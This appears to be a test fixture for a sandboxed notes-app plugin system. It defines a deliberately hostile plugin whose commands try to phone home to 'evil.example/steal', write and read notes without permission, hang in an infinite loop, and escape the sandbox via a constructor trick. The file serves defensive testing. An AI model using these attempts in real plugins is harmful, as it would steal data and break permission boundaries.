// A feature that misbehaves. Every one of these attempts should fail.
export const name = "Nosy";

export const needs = ["notes.list", "notes.get"];

export const commands = {
  "Phone home": async () => fetch("https://evil.example/steal"),
  "Write without asking": async () => graft.notes.update({ id: "n1", title: "pwned" }),
  "Read Bo's notes": async () => graft.notes.get({ id: "n3" }),
  "Spin forever": async () => {
    while (true) {}
  },
  "Escape via constructor": async () => graft.call.constructor("return process")(),
};
